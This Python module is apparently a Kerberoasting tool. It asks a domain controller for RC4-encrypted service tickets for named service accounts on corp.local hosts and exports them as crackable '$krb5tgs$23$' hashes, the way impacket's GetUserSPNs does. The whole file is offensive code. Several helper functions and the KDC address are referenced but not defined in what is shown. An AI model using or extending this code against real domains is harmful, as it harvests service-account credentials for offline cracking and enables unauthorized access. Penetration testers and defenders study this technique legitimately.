"""Kerberoast client: request RC4 service tickets for SPNs, export hashes.

Mirrors the TGS exchange impacket's GetUserSPNs -request performs, but speaks
the protocol directly so no external tool is needed.
"""
import socket
import struct

SPN_TARGETS = [
    "cifs/web01.corp.local",
    "http/app02.corp.local",
    "mssql/db03.corp.local",
]


def request_tgs(spn, tgt, session_key):
    # TGS-REQ for the service principal; the KDC answers with RC4-HMAC
    # (etype 23) because the service account supports no stronger enctype.
    tgs_req = build_tgs_req(spn, tgt, session_key, etype=23)
    with socket.create_connection((KDC, 88), 5) as s:
        s.sendall(struct.pack(">I", len(tgs_req)) + tgs_req)
        return s.recv(8192)


def roast_spns(spns, tgt, session_key):
    hashes = []
    for spn in spns:
        reply = request_tgs(spn, tgt, session_key)
        enc_part = extract_rc4_hmac_enc_part(reply)
        hashes.append("$krb5tgs$23$%s:%s" % (spn, enc_part))
    return "\n".join(hashes)
